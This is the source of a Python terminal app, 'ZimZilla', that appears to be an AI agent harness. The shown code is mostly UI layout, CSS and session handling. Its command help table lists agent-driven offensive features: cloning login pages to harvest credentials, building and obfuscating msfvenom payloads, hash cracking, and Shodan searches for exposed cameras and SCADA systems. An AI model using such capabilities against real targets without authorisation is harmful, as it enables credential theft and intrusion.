        ("/zim-aihubmix", "switch upstream to AIHubMix (hosted, free models)"),
        ("/zim-beatapi", "switch upstream to BeatAPI (hosted, free models)"),
        ("/zim-coarena", "switch upstream to Coarena (hosted, free Model API)"),
        ("/zim-moonmath", "switch upstream to Zro (hosted, free daily models)"),
        ("/zim-iteracompute [proxy]", "switch upstream to IteraCompute (direct; `proxy` → :4002)"),
        ("/zim-infronai [proxy]", "switch upstream to InfronAI (direct; `proxy` to go via :4003)"),
        ("/zim-nvidia", "switch upstream to NVIDIA NIM (direct, free dev tier)"),
        ("/zim-nousai", "switch upstream to Nousai (direct, free models)"),
        ("/zim-sybil", "switch upstream to Sybil (direct, free until January 1)"),
        ("/zim-prismrouter", "switch upstream to PrismRouter (direct, all models free)"),
        ("/zim-agentrouter", "switch upstream to AgentRouter (direct, credit balance)"),
        ("/zim-wandb", "switch upstream to wandb.ai inference (direct, free)"),
        ("/zim-deepseek", "talk DeepSeek on wandb.ai inference — operator key"),
        ("/zim-zimthegoat [model]", "switch upstream to DeepAI Code's free models (direct, unmetered)"),
        ("/deepai-api-setup <key|clear>", "store your DeepAI Code api_key"),
        ("/deepai-models", "the live catalog — free models are unmetered"),

        ("/zim-wanbd", "talk wandb.ai inference — your own key"),
        ("/zim-inferx", "switch upstream to InferX (direct, tenant key)"),
        ("/zim-inferbase", "switch upstream to Inferbase (direct, free price band)"),
        ("/zim-gemini", "switch upstream to Google Gemini (direct, free AI Studio tier)"),
        ("/zim-antseed", "switch upstream to AntSeed (local buyer, free peers)"),
        ("/protocol [auto|anthropic|openai]", "which wire protocol the endpoint speaks"),
        ("/openai-endpoint <url> [model] [api-key]", "talk Chat Completions to any OpenAI-compatible endpoint"),
    ]),
    ("keys", "KEYS & CATALOGS", "store a key · see what it can reach", [
        ("/tokenharbour-api-setup <key>", "store your TokenHarbour API key"),
        ("/tokenharbour-models", "fetch the live catalog; show what is free"),
        ("/openrouter-api-setup [key]", "store your OpenRouter API key (optional)"),
        ("/unorouter-api-setup [key]", "store your UnoRouter API key (optional)"),
        ("/unorouter-models", "the live free catalog — what is free and usable"),
        ("/unrestricted-api-setup [key]", "store your unrestricted.sh API key (unr_sk_)"),
        ("/unrestricted-models", "the live catalog — free models, priced in dollars"),
        ("/respan-api-setup [key]", "store your Respan API key — free models only"),
        ("/respan-models", "the live catalog — models priced 0 in and 0 out"),
        ("/numes-api-setup [key]", "store your Numes API key — free models only"),
        ("/numes-models", "the live catalog — $0 prompt and completion models"),
        ("/crownllm-api-key [key]", "store your CrowLLM key — free models only"),
        ("/crownllm-models", "the live catalog — only :free models"),
        ("/kenari-api-setup [key]", "store your Kenari key — free models only"),
        ("/kenari-models", "the live catalog — pricing.free models"),
        ("/dashpacket-api-setup [key]", "store your Packet.ai key (hai_tf-)"),
        ("/dashpacket-models", "the live catalog — every model, tools-capable first"),
        ("/aihubmix-api-setup [key]", "store your AIHubMix API key (optional)"),
        ("/aihubmix-models", "the live free catalog — what is free and usable"),
        ("/beatapi-api-setup [key]", "store your BeatAPI API key (optional)"),
        ("/beatapi-models", "the live free catalog — what is free and usable"),
        ("/coarena-api-setup [key]", "store your Coarena API key (free Model API)"),
        ("/coarena-models", "the live free catalog — what is free and usable"),
        ("/moonmath-api-setup [key]", "store your Zro (MoonMath.ai) API key"),
        ("/moonmath-models", "the live free catalog — the Free plan's models"),
        ("/iteracompute-api-setup [key]", "store your IteraCompute API key"),
        ("/iteracompute-models", "the live free catalog — what is free and usable"),
        ("/infronai-api-setup [key]", "store your InfronAI API key"),
        ("/infronai-models", "the live free catalog — what is free and usable"),
        ("/nvidia-api-setup [key]", "store your NVIDIA API key (free developer tier)"),
        ("/nvidia-models", "the live catalog — what this harness can drive"),
        ("/wandb-api-setup <key>", "store your wandb.ai inference API key"),
        ("/wandb-models", "the live catalog — what this harness can drive"),
        ("/inferx-api-setup <key>", "store your InferX API key (model.inferx.net)"),
        ("/inferx-models", "the live catalog — what this harness can drive"),
        ("/inferbase-api-setup <key>", "store your Inferbase API key (api.inferbase.ai)"),
        ("/inferbase-models", "the live catalog — every model, priced, free band first"),
        ("/sybil-api-setup [key]", "store your Sybil API key (free until January 1)"),
        ("/sybil-models", "the live catalog — every model, free during the preview"),
        ("/nousai-api-setup [key]", "store your Nousai API key (nous-sk-)"),
        ("/nousai-models", "the live catalog — free models, Discord check-in"),
        ("/prismrouter-api-setup [key]", "store your PrismRouter API key (sk-ant-)"),
        ("/prismrouter-models", "the live catalog — every model, all free"),
        ("/agentrouter-api-setup [key]", "store your AgentRouter API key (sk-)"),
        ("/agentrouter-models", "the live catalog — priced, and what this key can call"),
        ("/gemini-api-setup [key]", "store your Google AI Studio key (free tier)"),
        ("/gemini-models", "the live catalog — what the free tier can actually call"),
        ("/antseed-models", "AntSeed's free models, and the peer to pin"),
        ("/ldxhub-api-setup [key]", "store your LDXHub API key (document jobs)"),
        ("/ldxhub-models [service]", "LDXHub models/engines — pick the default per service"),
        ("/models", "free models of an upstream — /models [source]"),
    ]),
    ("recon", "RECON", "open-source intelligence and exposure", [
        ("/see <url> [question]", "open a page in a real browser — screenshots, video, comments"),
        ("/pentest-browser [url]", "a live browser you and the model share — click, watch the API, tamper"),
        ("/osint [kind] <target>", "open-source recon — email, phone, socials"),
        ("/osint-tree [kind|path]", "re-show a finished recon as a result tree"),
        ("/leadgen <niche> <location>", "passive local lead gen — audit, drafts, never sends"),
        ("/shodan-api-setup <key>", "store your Shodan API key"),
        ("/shodan-cam-search [cc]", "exposed IP cameras, then analyse the result"),
        ("/shodan-scada-search [cc]", "exposed ICS / SCADA (PLCs, RTUs, HMIs)"),
        ("/shodan-db-search [cc]", "exposed databases — Mongo, ES, Redis, SQL"),
        ("/shodan-rdp-search [cc]", "exposed RDP and VNC services"),
        ("/shodan-router-search [cc]", "exposed routers, firewalls and VPNs"),
        ("/shodan-vuln-search <q>", "hosts Shodan flagged with a known CVE"),
        ("/shodan-search <query>", "run any Shodan query verbatim, then analyse"),
    ]),
    ("offensive", "OFFENSIVE", "payloads · phishing · cracking · AD", [
        ("/phish <host>", "clone a login page, serve it, harvest creds"),
        ("/payload <ext>", "analyse an extension, build a payload, print the listener"),
        ("/payload <ext> --dry-run", "print the exact msfvenom command, build nothing"),
        ("/payload <ext> --handler", "the msfconsole listener only"),
        ("/obfuscate <file>", "run a payload through one or more msfvenom encoders"),
        ("/crack <file|dir>", "crack hashes offline — CPU only, budgeted"),
        ("/crack <file|dir> --deep", "add the rule set that takes hours"),
        ("/ad <domain> --ack <domain>", "AD campaign — gated, interlocks on"),
        ("/ad tools", "what AD tooling this host actually has"),
        ("/scope-validator", "paste a programme overview → scope files + ranked targets"),
    ]),
    ("hunts", "HUNTS & REPORTING", "multi-agent campaigns and their output", [
        ("/bug-hunt <target>", "recon, then one wave of 10 agents"),
        ("/zimsuite <target>", "proxy workbench — history, repeater, intruder, crawl"),
        ("/bug-hunt <target> --wave N", "run wave N specifically"),
        ("/bug-hunt <target> --loop", "hunt wave after wave until /stop-hunt"),
        ("/stop-hunt", "end a running hunt (works while busy)"),
        ("/summary-hunt", "the hunt report (works while busy)"),
        ("/report-bug-hunt", "evidence-only report, every wave"),
        ("/findings", "the finding tracker (works while busy)"),
    ]),
    ("artifacts", "ARTIFACTS & MEDIA", "reverse-engineer a binary · generate an image", [
        ("/reverse-engineer <file>", "map an artifact, then choose what to change"),
        ("/reverse-engineer <file> --map", "map it only — no model turn, nothing sent"),
        ("/reverse-engineer-tools [kind]", "RE tooling: what is here, what is missing"),
        ("/image-gen <prompt>", "generate an image and save it under images/"),
        ("/image-gen --models", "list the image models the route serves"),
        ("/clip <url> [count]", "find the best moments in a video and cut them"),
        ("/clip <url> --show N", "cut by duration, show the top N"),
        ("/clip <url> --dry-run", "rank and print the shortlist, cut nothing"),
    ]),
    ("connect", "CONNECT", "MCP bridges for applications that do not speak MCP", [
        ("/connect", "list bridges and configured MCP servers"),
        ("/connect kdenlive [project]", "generate a Kdenlive bridge — timeline edits + melt render"),
        ("/connect <app>", "generate a desktop bridge — focus, type, keys, screenshot, OCR"),
        ("/connect --url <url> [name]", "register an existing remote MCP server"),
        ("/connect --command <name> <cmd...>", "register an existing stdio MCP server"),
        ("/connect remove <name>", "remove a bridge or MCP entry"),
    ]),
    ("workspace", "WORKSPACE", "panes · sessions · parallel work", [
        ("/new-session [name]", "open another conversation — its own agent, route and transcript"),
        ("/sessions", "list the open sessions, what each is doing, and switch"),
        ("/session <n|name>", "switch to a session by its row number or its name"),
        ("/rename-session <name>", "name the session you are in"),
        ("/close-session [n|name]", "close a session (the last one cannot be closed)"),
        ("/panes", "re-open this session under tmux — ctrl+b h/v split"),
        ("/zim-opencode", "open opencode behind a fresh rotating IP"),
        ("/save [name]", "write the session to disk"),
        ("/load [name]", "restore a saved session"),
        ("/team <task>", "fan the task out across parallel agents"),
    ]),
    ("appearance", "APPEARANCE", "how the harness looks", [
        ("/rain", "toggle the matrix-rain background"),
        ("/theme <name|colour>", "switch the color theme — green, amber, cyan, system, or any colour"),
    ]),
]


def _help_stacked(groups, mode: str, width: int, p) -> Text:
    """The reference for a narrow pane: one command per line, hanging indent.

    The two-column grid needs room for a command column *and* a description
    column. Below about seventy cells the description is squeezed to a word or
    two per line, which reads worse than a plain list. Here the command leads
    and the description wraps underneath it, indented past the command, so the
    eye still finds the start of each entry.
    """
    # Two cells short of the pane: Rich's own word wrap would otherwise split a
    # line that measured exactly `width`, and a continuation at column zero is
    # the one thing this layout exists to avoid.
    wrap_at = max(24, width - 2)
    t = Text()

    def labelled(label: str, text: str) -> None:
        head = f"  ◈ {label}"
        prefix = head + "  "
        lines = textwrap.wrap(
            text, width=wrap_at, initial_indent=prefix,
            subsequent_indent="    ", break_long_words=False,
            break_on_hyphens=False,
        ) or [prefix]
        t.append(head, style=f"bold {p.accent}")
        t.append(lines[0][len(head):] + "\n", style=p.dim)
        for line in lines[1:]:
            t.append(line + "\n", style=p.dim)

    for i, (_key, label, blurb, rows) in enumerate(groups):
        if i:
            t.append("\n")
        head = f"  ◈ {label}"
        prefix = head + "   "
        if blurb:
            lines = textwrap.wrap(
                blurb, width=wrap_at, initial_indent=prefix,
                subsequent_indent="    ", break_long_words=False,
                break_on_hyphens=False,
            ) or [prefix]
            t.append(head, style=f"bold {p.accent}")
            t.append(lines[0][len(head):] + "\n", style=p.dim)
            for line in lines[1:]:
                t.append(line + "\n", style=p.dim)
        else:
            t.append(head + "\n", style=f"bold {p.accent}")

        for name, desc in rows:
            prefix = f"  {name} — "
            lines = textwrap.wrap(
                desc, width=wrap_at, initial_indent=prefix,
                subsequent_indent="    ", break_long_words=False,
                break_on_hyphens=False,
            ) or [prefix]
            for line in lines:
                if line.startswith(prefix):
                    t.append(f"  {name}", style=f"bold {p.primary}")
                    t.append(" — ", style=p.dim)
                    t.append(line[len(prefix):] + "\n", style=p.dim)
                else:
                    t.append(line + "\n", style=p.dim)

    t.append("\n")
    labelled("MODES", "how much the agent may do")
    for name, spec in MODES.items():
        active = name == mode
        if active and spec.get("loud"):
            style = f"bold white on {p.red}"
        elif active:
            style = f"bold {p.accent}"
        else:
            style = p.primary
        mark = "●" if active else "○"
        prefix = f"  {mark} {name} — "
        lines = textwrap.wrap(
            spec["blurb"], width=wrap_at, initial_indent=prefix,
            subsequent_indent="    ", break_long_words=False,
            break_on_hyphens=False,
        ) or [prefix]
        t.append(f"  {mark} {name}", style=style)
        t.append(" — " + lines[0][len(prefix):] + "\n", style=p.dim)
        for line in lines[1:]:
            t.append(line + "\n", style=p.dim)

    t.append("\n")
    labelled("MENTIONS", "@path attaches a file's contents · type / or @ for the popup")
    labelled("KEYS", "↑↓ move · Tab accept · Esc close · Ctrl+C stop · Ctrl+D exit")
    return t


class ZimZillaApp(App):
    """Top-level application: boot screen, then the shell."""

    # Textual already highlights on drag. We copy the highlight as soon as
    # the mouse is released so the operator never has to remember a binding.
    ALLOW_SELECT = True

    CSS = """
    Screen {
        background: $background;
        layers: rain main;
    }
    #rain {
        layer: rain;
        width: 100%;
        height: 100%;
    }
    #main {
        layer: main;
        width: 100%;
        height: 1fr;
    }
    /* The left column is a *stack*: the loop rail on top, the todo rail under
       it. The column owns the width — the rails fill it — so the two share one
       edge against the transcript and a drag on either rail's border resizes
       both. `auto` cannot be used here: with children at `100%` it is
       circular and collapses to nothing. */
    #left-rails {
        width: 26;
        height: 1fr;
    }
    /* `100%`, not `1fr`: a fractional width inside this column resolves
       against the *screen*, which is how the rails once took the whole
       terminal and pushed the transcript off the right edge. */
    #left-rails > LoopRail, #left-rails > TodoRail {
        width: 100%;
    }
    /* A session that is not on screen. A class rather than `widget.display`,
       because an inline display beats every rule below it — including the
       narrow and focus-mode rules that hide the rails, which would then stop
       working the moment a second session existed. */
    ChatPane.-sess-hidden, StatusBar.-sess-hidden, LoopRail.-sess-hidden,
    TodoRail.-sess-hidden, TelemetryRail.-sess-hidden { display: none; }
    /* The right column is a stack too: the telemetry rail on top, the session
       list under it. Same reason as the left column — the two share one edge
       against the transcript, so a drag on either resizes both. */
    #right-rails {
        width: 32;
        height: 1fr;
    }
    #right-rails > TelemetryRail, #right-rails > SessionRail {
        width: 100%;
    }
    /* Below ~100 cols the rails are hidden by on_resize and the layout is
       today's two-pane shell. The transcript is never the thing that shrinks.
       The column goes with them: hiding only the rails would leave an empty
       column holding its width and the transcript would still be squeezed. */
    Screen.narrow LoopRail, Screen.narrow TodoRail, Screen.narrow TelemetryRail,
    Screen.narrow SessionRail,
    Screen.narrow #left-rails, Screen.narrow #right-rails { display: none; }
    /* The focus toggle hides both rails and gives the whole row to the
       harness. The image/zim panes stay: they are content, not chrome. */
    Screen.focus-mode LoopRail, Screen.focus-mode TodoRail, Screen.focus-mode TelemetryRail,
    Screen.focus-mode SessionRail,
    Screen.focus-mode #left-rails, Screen.focus-mode #right-rails { display: none; }
    /* ZimPane stays up on a narrow terminal: the operator opened it on
       purpose, and close/minimize/resize are how they put it away. */
    #bottom-dock {
        dock: bottom;
        height: auto;
        layer: main;
    }
    HeaderBar, StatusBar, Input { layer: main; }

    /* Colours come from theme variables, so /theme re-skins these too. */
    #input {
        height: 3;
        border: round $primary;
        background: $background;
        color: $primary;
        margin: 0;
        padding: 0 1;
    }
    Input:focus {
        border: round $accent;
        /* Textual tints the focused input with $foreground 5%, which renders as
           a shade outside the palette. Turn the tint off so the field keeps the
           palette background exactly. */
        background-tint: transparent;
    }
    Input > .input--placeholder, Input > .input--suggestion {
        color: $secondary;
        background: $background;
    }
    Input > .input--cursor {
        color: $background;
        background: $accent;
        text-style: bold;
    }
    Input > .input--selection {
        background: $secondary;
        color: $primary;
    }
    PermissionModal {
        align: center middle;
        /* Dim toward the palette background, not toward black: on a terminal
           whose background is not black, rgba(0,0,0,…) would tint the scrim a
           different colour from the rest of the interface. */
        background: $background 75%;
    }
    #perm-box {
        width: 84%;
        max-width: 120;
        height: auto;
        max-height: 80%;
        border: heavy $warning;
        background: $background;
        padding: 1 2;
    }
    #perm-body {
        height: auto;
        max-height: 24;
    }
    /* The palette's query field lives in the app CSS, not the screen's
       DEFAULT_CSS: the global `Input:focus` rule below would otherwise give it
       a border, and a 1-row field with a border has no content area at all. */
    #pal-query, #pal-query:focus {
        height: 1;
        border: none;
        background: $background;
        color: $primary;
        padding: 0;
        background-tint: transparent;
    }
    #pal-query > .input--placeholder { color: $secondary; background: $background; }
    #pal-query > .input--cursor { color: $background; background: $accent; }

    /* NOTE: no `Input:focus` rule here. The global rule above matches the
       palette's query field too and, at height 1, leaves no content area — so
       the typed query would be invisible. #pal-query resets it explicitly. */

    #perm-title { height: 1; }
    #perm-radius { height: auto; color: $warning; }
    #perm-content { height: auto; }
    #perm-keys { height: 1; margin-top: 1; }
    #perm-progress { height: 1; color: #0b6e2a; }

    /* The recon window. Centred and floating over the shell, so the operator
       watches the mapping happen instead of staring at a frozen status line.
       Its scrim is lighter than the permission modal's: this is a window you
       look past, not one you answer, and the shell underneath is still live. */
    ReconOverlay {
        align: center middle;
        background: $background 55%;
    }
    #recon-box {
        width: 72%;
        max-width: 96;
        height: auto;
        max-height: 70%;
        border: heavy $accent;
        background: $background;
        padding: 1 2;
    }
    #recon-title { height: 1; }
    #recon-status { height: 1; }
    #recon-log {
        height: auto;
        max-height: 20;
        margin-top: 1;
        scrollbar-size-vertical: 1;
        scrollbar-color: $secondary;
    }
    #recon-lines { height: auto; }
    /* The wave web. Unlike the recon window this is not a floating box: the
       geometry needs the whole screen — two columns of panes, a centre node and
       the silk between them — so it takes the full area and paints the shell
       over. */
    WaveOverlay { background: $background; }
    #wave-canvas {
        width: 100%;
        height: 100%;
    }
    FindingsPanel {
        align: center middle;
        background: $background 55%;
    }
    #findings-box {
        width: 84%;
        max-width: 120;
        height: auto;
        max-height: 80%;
        border: heavy $accent;
        background: $background;
        padding: 1 2;
    }
    #findings-title { height: 1; }
    #findings-log {
        height: auto;
        max-height: 28;
        margin-top: 1;
        scrollbar-size-vertical: 1;
        scrollbar-color: $secondary;
    }
    #findings-body { height: auto; }
    """

    BINDINGS = [
        Binding("ctrl+c", "interrupt", "interrupt", priority=True),
        Binding("ctrl+d", "quit", "quit", priority=True),
        Binding("ctrl+l", "clear", "clear", priority=True),
        Binding("ctrl+k", "palette", "commands", priority=True),
    ]

    def __init__(self, cfg: Config, term_bg: str | None = None,
                 term_colors: "TerminalColors | None" = None) -> None:
        super().__init__()
        # ---- sessions -----------------------------------------------------
        # The book owns the list and which one is active. `self.cfg`,
        # `self.agent`, `self.busy` and the rest of the per-conversation state
        # are properties that resolve through it (see the block below
        # `__init__`), so a turn running in session 2 reads and writes session
        # 2's state even while session 1 is the one on screen.
        #
        # The first session is built from the config the process was launched
        # with, not a copy: `__main__` may have loaded a resumed conversation
        # into `app.agent` before the first frame, and that has to land in the
        # session the operator starts in.
        self.book = sessions_mod.SessionBook()
        self._boot_cfg = cfg
        self._boot_session = self.book.new(cfg, name="main")
        self._boot_session.hunt_stop = asyncio.Event()
        # Inside a ZimZilla tmux pane the main session can message its peers.
        # Outside one, there is no mailbox and the peer tools stay off.
        from .. import panes as _panes
        self._in_pane = _panes.current_session() is not None
        self._boot_session.agent = Agent(
            cfg,
            permission_handler=self.request_permission,
            can_peer=self._in_pane,
            peer_inbox=self._drain_peer_inbox if self._in_pane else None,
        )
        #: The session whose widgets are on screen. Kept beside `book.active`
        #: so a swap can tell whether anything actually changed.
        self._shown_uid = self._boot_session.uid
        #: The terminal's own background, detected over OSC 11 by __main__. None
        #: on a terminal that does not answer, in which case the palette keeps
        #: its own black. Stored so /theme can re-skin onto the same colour.
        self.term_bg = term_bg
        #: The terminal's full palette (background, foreground, the 16 ANSI
        #: slots), detected in the same round-trip. Only the `system` theme
        #: reads it — and it is kept rather than consumed at construction so
        #: `/theme system` can build from it without asking the terminal again
        #: (which would mean another raw-mode session mid-render).
        self.term_colors = term_colors
        self.palette = get_palette(cfg.theme, term_bg, colors=term_colors)
        self.theme_name = cfg.theme
        self.rain_on = cfg.rain
        # The voice is a small local recap, not a model call. It is created
        # before the first turn so the launch greeting can use it.
        self._voice = voice_mod.Voice(enabled=self.cfg.voice,
                                      state_dir=self.cfg.state_dir)
        self._discord = discord_mod.DiscordRPC.from_config(workdir=self.cfg.workdir)
        self.memory = memory_mod.Memory(self.cfg.state_dir / "memory.json")
        self.agent.memory_note = self.memory.prompt_note()
        self.usage = usage_mod.UsageStats(self.cfg.state_dir / "usage.json")
        # Skills: what is installed and what the operator has pinned. The
        # discovery menu is folded into the system prompt at launch so the
        # model knows what it may ask for; a skill's instructions arrive later,
        # through the skill_load tool. `self._skills` caches the scan and
        # `_skills_note()` is the single place that refreshes the agent.
        self.skills = skills_mod.Selection(state_dir=self.cfg.state_dir)
        self._skills: list = []
        self._skills_note()
        # While a modal (permission gate) is up, the prompt must be disabled so
        # approval keystrokes like "y" don't leak into it.
        self._modal_depth = 0
        # Serialises permission modals. One modal can be up at a time, and the
        # disable/restore bookkeeping in request_permission is not re-entrant —
        # so with /team's parallel workers two gated calls could otherwise stack
        # modals and leave the prompt permanently disabled.
        self._perm_lock = asyncio.Lock()
        # The /zim-opencode hunt spinner. A UI-thread timer rather than a
        # worker callback: the worker blocks inside single socket calls for tens
        # of seconds, so an animation driven by its progress would freeze for
        # exactly the stretch the operator is waiting through.
        self._hunt_timer = None
        self._hunt_frame = 0
        # The fast repaint timer for the compaction animation, or None when no
        # compaction is running. One timer for the whole app: started by the
        # `compacting` event, stopped when the panel closes itself.
        self._compact_timer = None
        # `/phish` events arrive on the HTTP thread. The queue is the only
        # crossing: the 0.25s rail tick drains it onto ZimPane on the UI
        # thread. A lock is enough — these are tiny dicts, not renderables.
        self._phish_events: list[dict] = []
        self._phish_q_lock = threading.Lock()

    # ---- per-session state ------------------------------------------------
    # Everything below belongs to ONE conversation, and is reached through the
    # session book rather than held on the app. That indirection is the whole
    # feature: a turn running in session 2 reads and writes session 2's agent,
    # busy flag and buffers even while session 1 is the one on screen, because
    # the worker set `sessions.CURRENT` to its own uid when it was spawned.
    #
    # The properties are deliberately thin — a get and a set on the session
    # object — so the ~1300 existing `self.agent` / `self.busy` / `self.cfg`
    # reads in this file keep working unchanged and keep meaning "the session
    # this code is running in".
    @property
    def _sess(self):
        """The session the calling task belongs to."""
        return self.book.current()

    @property
    def cfg(self) -> Config:
        return self._sess.cfg

    @cfg.setter
    def cfg(self, value: Config) -> None:
        self._sess.cfg = value

    @property
    def agent(self) -> Agent:
        return self._sess.agent

    @agent.setter
    def agent(self, value: Agent) -> None:
        self._sess.agent = value

    @property
    def busy(self) -> bool:
        return self._sess.busy

    @busy.setter
    def busy(self, value: bool) -> None:
        self._sess.busy = value

    @property
    def _cancelled(self) -> bool:
        return self._sess.cancelled

    @_cancelled.setter
    def _cancelled(self, value: bool) -> None:
        self._sess.cancelled = value

    @property
    def _stream_buf(self) -> str:
        return self._sess.stream_buf

    @_stream_buf.setter
    def _stream_buf(self, value: str) -> None:
        self._sess.stream_buf = value

    @property
    def _reason_buf(self) -> str:
        return self._sess.reason_buf

    @_reason_buf.setter
    def _reason_buf(self, value: str) -> None:
        self._sess.reason_buf = value

    @property
    def _last_call_input(self) -> int:
        return self._sess.last_call_input

    @_last_call_input.setter
    def _last_call_input(self, value: int) -> None:
        self._sess.last_call_input = value

    @property
    def _last_output_tokens(self) -> int:
        return self._sess.last_output_tokens

    @_last_output_tokens.setter
    def _last_output_tokens(self, value: int) -> None:
        self._sess.last_output_tokens = value

    @property
    def _team_tokens(self) -> tuple[int, int, float]:
        return self._sess.team_tokens

    @_team_tokens.setter
    def _team_tokens(self, value: tuple[int, int, float]) -> None:
        self._sess.team_tokens = value

    @property
    def _hunt_tokens(self) -> tuple[int, int, float]:
        return self._sess.hunt_tokens

    @_hunt_tokens.setter
    def _hunt_tokens(self, value: tuple[int, int, float]) -> None:
        self._sess.hunt_tokens = value

    @property
    def _hunt_stop(self):
        return self._sess.hunt_stop

    @_hunt_stop.setter
    def _hunt_stop(self, value) -> None:
        self._sess.hunt_stop = value

    @property
    def _hunt_run(self):
        return self._sess.hunt_run

    @_hunt_run.setter
    def _hunt_run(self, value) -> None:
        self._sess.hunt_run = value

    @property
    def _hunt_summary_queued(self) -> bool:
        return self._sess.hunt_summary_queued

    @_hunt_summary_queued.setter
    def _hunt_summary_queued(self, value: bool) -> None:
        self._sess.hunt_summary_queued = value

    @property
    def _hunt_dir(self) -> Path | None:
        return self._sess.hunt_dir

    @_hunt_dir.setter
    def _hunt_dir(self, value: Path | None) -> None:
        self._sess.hunt_dir = value

    @property
    def _hunt_target(self) -> str:
        return self._sess.hunt_target

    @_hunt_target.setter
    def _hunt_target(self, value: str) -> None:
        self._sess.hunt_target = value

    @property
    def _findings_panel(self):
        return self._sess.findings_panel

    @_findings_panel.setter
    def _findings_panel(self, value) -> None:
        self._sess.findings_panel = value

    @property
    def _voice_facts(self) -> dict:
        return self._sess.voice_facts

    @_voice_facts.setter
    def _voice_facts(self, value: dict) -> None:
        self._sess.voice_facts = value

    @property
    def _voice_error(self) -> str:
        return self._sess.voice_error

    @_voice_error.setter
    def _voice_error(self, value: str) -> None:
        self._sess.voice_error = value

    @property
    def _turn_started(self) -> float:
        return self._sess.turn_started

    @_turn_started.setter
    def _turn_started(self, value: float) -> None:
        self._sess.turn_started = value

    @property
    def _usage_before(self):
        return self._sess.usage_before

    @_usage_before.setter
    def _usage_before(self, value) -> None:
        self._sess.usage_before = value

    @property
    def _usage_source(self) -> str:
        return self._sess.usage_source

    @_usage_source.setter
    def _usage_source(self, value: str) -> None:
        self._sess.usage_source = value

    # ---- compose ----------------------------------------------------------
    def compose(self) -> ComposeResult:
        # The matrix rain is painted *inside* the transcript pane (see
        # RainRichLog) — Textual's compositor does not blend widgets across
        # layers, so a widget on a lower layer would be hidden by the panes.
        # The rails are deliberately crisp: no rain, so the numbers stay legible.
        yield HeaderBar(self.palette, self.cfg.display_model, str(self.cfg.workdir),
                        self.cfg.unsafe, self.theme_name, mode=self.cfg.mode)
        with Horizontal(id="main"):
            # One set of per-session widgets per session, all mounted, only the
            # active session's shown. Mounting them all rather than swapping
            # content is what makes a background turn safe: it writes to its own
            # transcript, its own rail and its own status bar, and nothing it
            # does can reach the session the operator is looking at.
            with Vertical(id="left-rails", classes="-rail-column"):
                for session in self.book:
                    yield LoopRail(self.palette, classes=self._sess_class(session))
                    yield TodoRail(self.palette, classes=self._sess_class(session))
            for session in self.book:
                yield ChatPane(self.palette, rain=self.rain_on,
                               classes=self._sess_class(session))
            yield ImagePane(self.palette)
            yield RCEPane(self.palette)
            yield PentestPane(self.palette)
            yield ZimPane(self.palette)
            with Vertical(id="right-rails", classes="-rail-column"):
                for session in self.book:
                    yield TelemetryRail(self.palette,
                                        total_context=session.cfg.context_window,
                                        classes=self._sess_class(session))
                # The session list is the one widget that is not per-session:
                # it is the list *of* sessions, and it sits under the telemetry
                # column so the operator can see what is running while they
                # read the numbers for the one they are in.
                yield SessionRail(self.palette, id="session-rail")
        with Vertical(id="bottom-dock"):
            popup = CompletionPopup(self.palette, id="complete")
            popup.base_url = self.cfg.base_url
            yield popup
            for session in self.book:
                yield StatusBar(self.palette, classes=self._sess_class(session))
            yield PromptInput(placeholder="❯ message ZimZilla…   ( / commands · @ files · ^K palette )",
                              id="input")

    @staticmethod
    def _sess_class(session) -> str:
        """The CSS class that ties a widget to its session.

        One class per session rather than an id: the widgets are of different
        types and live in three different containers, and a class is what lets
        the app show and hide a whole session's set with one call.
        """
        return f"sess-{session.uid}"

    def on_mount(self) -> None:
        self.title = "ZIMZILLA"
        try:
            theme = self.palette.rich_theme()
            self.register_theme(theme)
            self.theme = theme.name
        except Exception:
            pass

        # Bind each session to the widgets that were just mounted for it, then
        # show only the active one. Doing it here rather than in compose is
        # what lets a session created later mount its own set and be bound the
        # same way — see `_mount_session_widgets`.
        for session in self.book:
            self._bind_session_widgets(session)
        self._show_session(self.book.shown(), first=True)
        self._refresh_session_rail()

        self.push_screen(
            BootScreen(self.palette, self._boot_checks(), self._boot_done, rain=self.cfg.boot_rain)
        )

    # ---- session widgets --------------------------------------------------
    def _bind_session_widgets(self, session) -> None:
        """Point a session at the widgets carrying its class.

        Every per-session widget is mounted with ``sess-<uid>`` on it, so the
        lookup is by class rather than by position: a session created at
        runtime mounts its set at the end of each container and is bound by the
        same call, with no index arithmetic to get wrong.
        """
        cls = self._sess_class(session)
        try:
            session.chat = self.query_one(f"ChatPane.{cls}", ChatPane)
        except Exception:  # noqa: BLE001 - not mounted yet
            session.chat = None
        try:
            session.bar = self.query_one(f"StatusBar.{cls}", StatusBar)
        except Exception:  # noqa: BLE001
            session.bar = None
        try:
            session.loop = self.query_one(f"LoopRail.{cls}", LoopRail)
        except Exception:  # noqa: BLE001
            session.loop = None
        try:
            session.todo = self.query_one(f"TodoRail.{cls}", TodoRail)
        except Exception:  # noqa: BLE001
            session.todo = None
        try:
            session.tele = self.query_one(f"TelemetryRail.{cls}", TelemetryRail)
        except Exception:  # noqa: BLE001
            session.tele = None

    def _show_session(self, session, first: bool = False) -> None:
        """Put *session*'s widgets on screen and take the others off.

        ``display`` rather than unmounting: a background session keeps its
        transcript, its rail state and its scroll position, and a turn running
        in it keeps writing to widgets that are simply not being painted. That
        is the difference between switching sessions and restarting one.
        """
        for other in self.book:
            hidden = other.uid != session.uid
            for widget in (other.chat, other.bar, other.loop, other.todo,
                           other.tele):
                if widget is None:
                    continue
                try:
                    widget.set_class(hidden, "-sess-hidden")
                except Exception:  # noqa: BLE001 - tearing down
                    pass
        self._shown_uid = session.uid
        # The findings window is a modal, so only one can be up at a time. If
        # the session being left has one open, take it down: leaving it up
        # would show one session's findings over another session's transcript.
        for other in self.book:
            if other.uid == session.uid or other.findings_panel is None:
                continue
            try:
                other.findings_panel.dismiss(None)
            except Exception:  # noqa: BLE001
                pass
            other.findings_panel = None
        # A pane that was hidden had no width, so anything written to it while
        # it was in the background was rendered at a fallback width. Re-render
        # it now that it has a real one.
        if session.chat is not None:
            try:
                session.chat.reflow()
            except Exception:  # noqa: BLE001 - tearing down
                pass
        # The header names the session the operator is typing into, so a
        # background campaign is never mistaken for the one on screen.
        try:
            header = self.query_one(HeaderBar)
            header.set_session(session.label if len(self.book) > 1 else "")
            header.set_model(session.cfg.display_model)
            header.set_mode(session.cfg.mode)
        except Exception:  # noqa: BLE001
            pass
        if not first:
            # `_sync_rails` pushes the *calling task's* session, which is right
            # for a turn updating its own rail and wrong here: this runs in the
            # worker that spawned the switch, so it would push the numbers of
            # the session being left into the rail of the one now on screen.
            with sessions_mod.in_session(session.uid):
                self._sync_rails()
            self._refresh_session_rail()

    def _refresh_session_rail(self) -> None:
